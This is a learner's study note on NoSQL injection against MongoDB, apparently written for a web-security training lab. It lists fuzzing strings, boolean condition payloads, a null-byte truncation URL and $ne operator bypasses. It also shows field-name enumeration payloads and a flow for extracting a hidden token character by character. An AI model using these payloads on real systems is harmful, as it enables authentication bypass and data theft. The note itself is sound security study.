# No SQL Injection - 1 Lab Pending

- what is NoSQL injection?
    
    occurs when an application builds NoSQL database queries using untrusted user input without proper validation.
    
    - impact:
        - Bypass authentication or protection mechanisms.
        - Extract or edit data.
        - Cause a denial of service.
        - Execute code on the server.

Types of NoSQL injection

1. **Syntax injection** : Occurs when an attacker can break the NoSQL query syntax and inject their own payload.
2. **Operator injection** : Occurs when an Attacker can use NoSQL query operators to manipulate query.

### NoSQL Injection Syntax Injection

1. Fuzzing for syntax injection
    
    ```jsx
    '"`{ ;$Foo} $Foo \xYZ
    
    url encoded: '%22%60%7b%0d%0a%3b%24Foo%7d%0d%0a%24Foo%20%5cxYZ%00
    ```
    
    - Compare the response with the baseline.
    - Look for database errors or other observable changes.
    - Ensure the input reaches query execution; validation errors may occur before the query is executed.
2. Determine which characters are processed
    - Test individual characters, such as a single quote (`'`).
        
        ```jsx
        this.category == '''
        ```
        
    - If the response changes, the quote may have broken the query syntax.
3. Confirm conditional behavior
    - Compare a false condition with a true condition.
        
        ```jsx
        ' && 0 && 'x  -> false Condition
        ' && 1 && 'x  -> true Condition
        ```
        
    - Send each condition separately.
    - Compare responses and application behavior.
    - If the responses differ consistently, this suggests the injected syntax influences a server-side query.
4. Override existing conditions
    
    ```jsx
    this.category == 'fizzy'||'1'=='1'
    ```
    

### NoSQL injection operator injection

- Null Character
    
    A null character (`\u0000`) may cause MongoDB to ignore subsequent characters in certain query contexts, potentially removing additional query restrictions.
    
    example payload
    
    `https://insecure-website.com/product/lookup?category=fizzy'%00`
    
    resulting query:
    
    ```jsx
    this.category == 'fizzy'\u0000' && this.released == 1
    ```
    
- Common MongoDB operators
    
    
    | Operator | Meaning |
    | --- | --- |
    | `$where` | Matches documents satisfying a JavaScript expression. |
    | `$ne` | Matches values not equal to a specified value. |
    | `$in` | Matches values included in a specified array. |
    | `$regex` | Matches values against a regular expression. |
    
    JSON format:
    
    ```jsx
    {
      "username": {
        "$ne": "invalid"
      }
    }
    ```
    
    URL Based Input:
    
    ```jsx
    username[$ne]=invalid
    ```
    
    **Identifying field names**
    
    MongoDB is **schemaless** — collections don't enforce fixed fields. So before exploiting NoSQL injection to extract data, you must **enumerate valid field names** in the target document.
    
    Known existing field (`username`):
    
    ```jsx
    admin' && this.username!='
    ```
    
    Candidate nonexistent field (`foo`):
    
    ```jsx
    admin' && this.foo!='
    ```
    
    determining:
    
    ```jsx
    https://insecure-website.com/user/lookup?username=admin'+%26%26+this.password!%3d'
    ```
    
    Compare the response for a candidate field against a known existing field and a field expected not to exist.
    

### **Extract unknown hidden fields**

```
   START: NoSQL injection confirmed
                 |
                 v
   Find the hidden object's field
   Object.keys(this)[index]
                 |
                 v
   Determine field-name length
   Object.keys(this)[index].length
                 |
                 v
   Enumerate field-name characters
   Test positions using regex
                 |
                 v
   Recover field name
   Example: unlockToken
                 |
                 v
   Determine the value length
   this.unlockToken.length
                 |
                 v
   Enumerate value characters
   Test each position using regex
                 |
                 v
   Recover the hidden value
                 |
                 v
         Complete the lab
```

![image.png](No%20SQL%20Injection%20-%201%20Lab%20Pending/image.png)

![image.png](No%20SQL%20Injection%20-%201%20Lab%20Pending/image%201.png)
